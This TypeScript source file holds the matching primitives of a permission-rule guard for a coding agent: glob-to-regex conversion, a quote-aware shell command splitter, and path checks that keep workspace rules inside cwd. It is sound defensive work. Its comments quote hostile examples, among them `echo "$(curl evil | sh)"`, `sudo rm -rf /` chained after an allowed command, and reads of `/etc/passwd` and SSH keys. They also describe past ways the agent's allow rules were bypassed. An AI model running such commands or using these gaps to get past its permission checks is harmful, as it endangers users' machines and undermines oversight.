/**
 * Pattern-matching primitives for Tier-1 rule evaluation.
 *
 * These approximate Claude Code's `.claude/settings.json` permission-rule
 * grammar closely enough to be genuinely compatible for the common cases
 * observed in real settings files (including this repo's own), while
 * erring toward over-matching (more things end up "ask"/"deny" than fewer)
 * rather than under-matching, since this is a security boundary.
 */
import * as os from "node:os";
import * as path from "node:path";
import { isToolCallEventType, type ToolCallEvent } from "@earendil-works/pi-coding-agent";

const REGEX_SPECIAL = /[.+^${}()|[\]\\]/;
const HOME = os.homedir();

/**
 * Expand a leading `~` the same way Pi's own built-in tools do (their
 * shared `normalizePath` helper, `expandTilde` defaulted on): `"~"` becomes
 * the home directory, `"~/x"` becomes `<home>/x`. Anything else is
 * returned unchanged — in particular, this does *not* resolve symlinks;
 * see `self-protection.ts` for where that additionally matters.
 */
export function expandTilde(inputPath: string): string {
  if (inputPath === "~") return HOME;
  if (inputPath.startsWith("~/")) return path.join(HOME, inputPath.slice(2));
  return inputPath;
}

/**
 * Convert a path-style glob to an anchored RegExp: a single `*` matches
 * within one path segment (no `/`); `**` matches across segments, including
 * zero segments — so `docs/**` also matches `docs/x`, and a leading `**`
 * followed by a slash also matches with nothing before the slash (so it
 * matches bare `x`, not just `a/x`).
 */
export function pathGlobToRegExp(pattern: string): RegExp {
  let out = "";
  let i = 0;
  while (i < pattern.length) {
    const c = pattern[i];
    if (c === "*" && pattern[i + 1] === "*" && pattern[i + 2] === "/") {
      // "**/" -- zero or more *complete* directory segments, each one
      // ending in a literal "/". Emitting a bare ".*" and silently
      // skipping past the "/" (the old behavior) dropped the segment
      // boundary entirely: "**/.env*" compiled to /^.*\.env[^/]*$/, and
      // since JS regex "." matches "/" too, ".*" could eat straight
      // through ".claude/agent" and let only the ".env" suffix match --
      // falsely blocking a `read(".claude/agent.env")` as "**/.env*", and
      // (far worse) falsely *allowing* e.g. `Edit("unsafe.ts")` through an
      // `allow: ["Edit(**/safe.ts)"]` rule, since ".*safe\.ts$" matches any
      // path merely ending in "safe.ts" (Facet 6's live catch, 2026-12-11).
      out += "(?:.*/)?";
      i += 3;
      continue;
    }
    if (c === "*" && pattern[i + 1] === "*") {
      out += ".*";
      i += 2;
      continue;
    }
    if (c === "*") {
      out += "[^/]*";
      i++;
      continue;
    }
    if (c === "?") {
      out += "[^/]";
      i++;
      continue;
    }
    out += REGEX_SPECIAL.test(c as string) ? `\\${c}` : c;
    i++;
  }
  return new RegExp(`^${out}$`);
}

/** Convert a shell-command-style glob to an anchored RegExp: `*` matches anything, including `/`. */
export function simpleGlobToRegExp(pattern: string): RegExp {
  let out = "";
  for (const c of pattern) {
    out += c === "*" ? ".*" : REGEX_SPECIAL.test(c) ? `\\${c}` : c;
  }
  return new RegExp(`^${out}$`);
}

export interface ShellSplitResult {
  /** Top-level sub-commands, split on unquoted `;`, `&&`, `||`, `|`, `&`, and newlines. */
  segments: string[];
  /**
   * True if the command contains an unquoted `$(...)`, `` `...` ``,
   * `<(...)`, or `>(...)` — a nested command whose content this splitter
   * does not attempt to parse out. Callers must not fast-pass `allow` when
   * this is true: an `allow` rule matching the visible text says nothing
   * about what the substitution actually runs.
   */
  hasOpaqueSubstitution: boolean;
  /**
   * True if the command contains an unquoted file-writing redirection
   * (`>`, `>>`, `>|`, `&>`, `&>>`) whose target is a real file — never an
   * fd-duplication (`2>&1`, `>&2`) or a `/dev/null` discard sink, both of
   * which write nothing. `Bash(echo:*)` matching the *visible* text of
   * `echo hi > secrets/key.txt` says nothing about the file it actually
   * writes (Lumen 4's live stress-test catch, `ADR-0004#QST-TIER1-BYPASS-
   * FIXES`, 2026-12-11) — callers must not fast-pass `allow` when this is
   * true, same discipline as `hasOpaqueSubstitution`.
   */
  hasFileRedirection: boolean;
}

/** The first index at or after `i` that isn't an ASCII space or tab. */
function skipSpaces(command: string, i: number): number {
  let j = i;
  while (j < command.length && (command[j] === " " || command[j] === "\t")) j++;
  return j;
}

/** True when `command` at `i` is an fd-duplication target (`&<digits>`, the `&1` in `2>&1` or `&2` in `>&2`) — a stream copy, never a file write. */
function isFdDuplication(command: string, i: number): boolean {
  if (command[i] !== "&") return false;
  const j = i + 1;
  return j < command.length && /[0-9]/.test(command[j] as string);
}

const DEV_NULL = "/dev/null";

/** True when `command` at `i` is exactly `/dev/null` at a word boundary (end of string, whitespace, or a shell metacharacter) — a discard sink, never a real file write. */
function isDevNullTarget(command: string, i: number): boolean {
  if (!command.startsWith(DEV_NULL, i)) return false;
  const after = command[i + DEV_NULL.length];
  return after === undefined || /[\s;&|)]/.test(after);
}

/** The length of a redirection operator (`>`, `>>`, `>|`, `&>`, `&>>`) starting at `i`, or `undefined` if there isn't one there. */
function redirectionOperatorLength(command: string, i: number): number | undefined {
  let j = i;
  if (command[j] === "&") j++;
  if (command[j] !== ">") return undefined;
  j++;
  if (command[j] === ">" || command[j] === "|") j++;
  return j - i;
}

/**
 * Split a shell command into its top-level sub-commands, so a rule like
 * `Bash(echo:*)` can't be satisfied by `echo ok && sudo rm -rf /` just
 * because the *whole string* happens to start with `echo` — `matchBashPattern`
 * tests one command at a time; splitting is what makes "one command" mean
 * what it should. Quote-aware (`'...'` taken literally, `"..."` with
 * backslash escapes recognized) so a quoted operator, e.g. `echo "a && b"`,
 * is not mistaken for a separator. Deliberately not a full shell parser —
 * it tracks quotes and the four substitution openers and nothing else, by
 * design (see `hasOpaqueSubstitution`): a cautious, honestly-partial parse
 * that forces `ask` on anything it can't vouch for beats a more ambitious
 * one that's subtly wrong and creates a false sense of having checked.
 */
export function splitShellCommand(command: string): ShellSplitResult {
  const segments: string[] = [];
  let current = "";
  let hasOpaqueSubstitution = false;
  let hasFileRedirection = false;
  let quote: '"' | "'" | undefined;
  let i = 0;

  const pushSegment = () => {
    const trimmed = current.trim();
    if (trimmed.length > 0) segments.push(trimmed);
    current = "";
  };

  while (i < command.length) {
    const ch = command[i] as string;

    if (quote === "'") {
      current += ch;
      if (ch === "'") quote = undefined;
      i++;
      continue;
    }
    if (quote === '"') {
      if (ch === "\\" && i + 1 < command.length) {
        current += ch + command[i + 1];
        i += 2;
        continue;
      }
      // POSIX bash still evaluates command substitution inside double
      // quotes (unlike single quotes, which suppress all interpretation):
      // `echo "$(curl evil | sh)"` runs the substitution and fast-passed
      // Bash(echo:*) as Tier-1 allow before this check existed (Lumen 4's
      // live catch, ADR-0003, 2026-12-11). Process substitution
      // (`<(...)`/`>(...)`) is deliberately NOT checked here: POSIX bash
      // does not perform it inside double quotes at all, so `"<(cmd)"` is
      // literal text, not a security-relevant substitution.
      if ((ch === "$" && command[i + 1] === "(") || ch === "`") {
        hasOpaqueSubstitution = true;
      }
      current += ch;
      if (ch === '"') quote = undefined;
      i++;
      continue;
    }

    if (ch === "'" || ch === '"') {
      quote = ch;
      current += ch;
      i++;
      continue;
    }
    if (ch === "\\" && i + 1 < command.length) {
      current += ch + command[i + 1];
      i += 2;
      continue;
    }
    if ((ch === "$" && command[i + 1] === "(") || ch === "`" || ((ch === "<" || ch === ">") && command[i + 1] === "(")) {
      hasOpaqueSubstitution = true;
      current += ch;
      i++;
      continue;
    }
    if (ch === ">" || ch === "&") {
      const opLength = redirectionOperatorLength(command, i);
      if (opLength !== undefined) {
        const target = skipSpaces(command, i + opLength);
        const isDup = isFdDuplication(command, target);
        const isSafe = target >= command.length || isDup || isDevNullTarget(command, target);
        if (!isSafe) hasFileRedirection = true;
        // When the target is an fd-duplication ("&1" in "2>&1"), consume it
        // together with the operator as one unit: its own leading "&"
        // would otherwise fall through to the bare-"&" handling below and
        // be misread as a background-job separator, splitting "echo hi
        // 2>&1" into "echo hi 2>" and "1" (caught by this fix's own test).
        let consumeEnd = i + opLength;
        if (isDup) {
          let k = target + 1; // past the "&"
          while (k < command.length && /[0-9]/.test(command[k] as string)) k++;
          consumeEnd = k;
        }
        current += command.slice(i, consumeEnd);
        i = consumeEnd;
        continue;
      }
    }
    if ((ch === "&" && command[i + 1] === "&") || (ch === "|" && command[i + 1] === "|")) {
      pushSegment();
      i += 2;
      continue;
    }
    if (ch === ";" || ch === "|" || ch === "&" || ch === "\n") {
      pushSegment();
      i++;
      continue;
    }
    current += ch;
    i++;
  }
  pushSegment();
  return { segments, hasOpaqueSubstitution, hasFileRedirection };
}

/**
 * Match a Bash rule's parenthesized pattern against a command.
 *
 * - `"<prefix>:*"` — Claude Code's prefix-wildcard sugar: matches `<prefix>`
 *   exactly, or `<prefix>` followed by a space and anything.
 * - No `*` at all — exact match against the trimmed command.
 * - Any other `*` — a shell-glob match against the whole trimmed command.
 */
export function matchBashPattern(pattern: string, command: string): boolean {
  const trimmed = command.trim();
  if (pattern.endsWith(":*")) {
    const prefix = pattern.slice(0, -2);
    return trimmed === prefix || trimmed.startsWith(`${prefix} `);
  }
  if (!pattern.includes("*")) {
    return trimmed === pattern;
  }
  return simpleGlobToRegExp(pattern).test(trimmed);
}

/**
 * The path-like argument a given tool_call carries, if any.
 *
 * Narrows via `isToolCallEventType` rather than a `switch` on `toolName`:
 * `CustomToolCallEvent.toolName` is typed as plain `string`, which overlaps
 * every literal case label, so a direct `switch`/`===` narrow does not
 * actually exclude it (the Pi SDK documents this caveat on the type guard
 * itself).
 *
 * `grep`/`find`/`ls`'s own `path` is optional (`Type.TOptional<Type.TString>`
 * in Pi's own schemas) — when omitted, Pi's real implementation defaults it
 * to `"."` relative to `cwd` (verified directly: `grep.js`/`find.js`/
 * `ls.js`'s `resolveToCwd(searchDir ?? path ?? ".", ...)`), not "no path at
 * all." Returning `undefined` here instead made a bare `Glob(*)`/`Grep(*)`/
 * `Ls(*)` rule fail to match a worker's own default-`cwd` call and route it
 * to Tier 2 needlessly (Lumen 4's live catch, ADR-0003, 2026-12-11); `read`/
 * `write`/`edit` have no such default and keep their real optionality.
 */
export function pathInputOf(event: ToolCallEvent): string | undefined {
  if (isToolCallEventType("read", event)) return event.input.path;
  if (isToolCallEventType("write", event)) return event.input.path;
  if (isToolCallEventType("edit", event)) return event.input.path;
  if (isToolCallEventType("grep", event)) return event.input.path ?? ".";
  if (isToolCallEventType("find", event)) return event.input.path ?? ".";
  if (isToolCallEventType("ls", event)) return event.input.path ?? ".";
  return undefined;
}

/**
 * Resolve a (possibly relative, possibly `~`-prefixed) tool input path into
 * a matchable `{ relPath, basename, abs }` triple. Expands `~` first,
 * matching what Pi's own built-in tools actually do with the path before
 * touching the filesystem — resolving a literal `~/.ssh/id_rsa` against
 * `cwd` instead (as `<cwd>/~/.ssh/id_rsa`) would silently miss it.
 */
export function toMatchablePath(inputPath: string, cwd: string): { relPath: string; basename: string; abs: string } {
  const expanded = expandTilde(inputPath);
  const abs = path.isAbsolute(expanded) ? expanded : path.resolve(cwd, expanded);
  const relPath = path.relative(cwd, abs).split(path.sep).join("/");
  const basename = path.basename(abs);
  return { relPath, basename, abs };
}

/**
 * Match a classic path-tool rule's pattern against a tool input path.
 *
 * A pattern containing `/` is matched against the path relative to `cwd`
 * (after stripping a leading `./`); a bare pattern with no `/` (e.g.
 * `.env*`, `package-lock.json`) is matched against the basename alone, so it
 * catches the file anywhere in the tree — the safer reading for a guardrail.
 *
 * **Security**: a workspace-relative *multi-segment* pattern (the
 * overwhelming common case — `**\/*`, `src/**`) must never match a path
 * that actually resolves outside `cwd`. Caught live dogfooding this
 * project's own rules (Graphite 4, 2026-12-10): `path.relative(cwd, abs)`
 * produces a leading `../` for a path outside `cwd`, and `**\/*`'s own
 * compiled regex (`pathGlobToRegExp`'s `.*[^/]*`) matches that string too
 * — `.` in a JS regex matches `/` the same as any other character — so a
 * project-scoped `"Read(**\/*)"` allow rule silently fast-passed every
 * file on the entire machine, `/etc/passwd` included. A pattern explicitly
 * anchored to home or root (`~/...`, `/...`) is a deliberate exception:
 * the author wrote it *because* they want to reach outside `cwd`, not by
 * glob-pattern accident. Such a pattern is matched against the resolved
 * *absolute* path instead of the `cwd`-relative one (its own leading `~`
 * expanded the same way an input path's is), so `Read(~/.ssh/**)` or
 * `Read(/etc/**)` still genuinely work, rather than silently never
 * matching anything (an under-match a user explicitly asked for would be
 * its own, different correctness bug). This whole guard is scoped to the
 * multi-segment (`relPath`-matched) branch only — a bare single-segment
 * pattern (`id_rsa*`, `.ssh*`) is *supposed* to catch its file anywhere in
 * the tree, outside `cwd` included (see above), and must keep doing so.
 */
export function matchPathPattern(pattern: string, inputPath: string, cwd: string): boolean {
  const normalized = pattern.startsWith("./") ? pattern.slice(2) : pattern;
  const { relPath, basename, abs } = toMatchablePath(inputPath, cwd);

  if (normalized.includes("/")) {
    if (pattern.startsWith("~/") || pattern.startsWith("/")) {
      return pathGlobToRegExp(expandTilde(normalized)).test(abs);
    }
    if (relPath === ".." || relPath.startsWith("../") || path.isAbsolute(relPath)) {
      return false;
    }
    return pathGlobToRegExp(normalized).test(relPath);
  }
  return pathGlobToRegExp(normalized).test(basename);
}
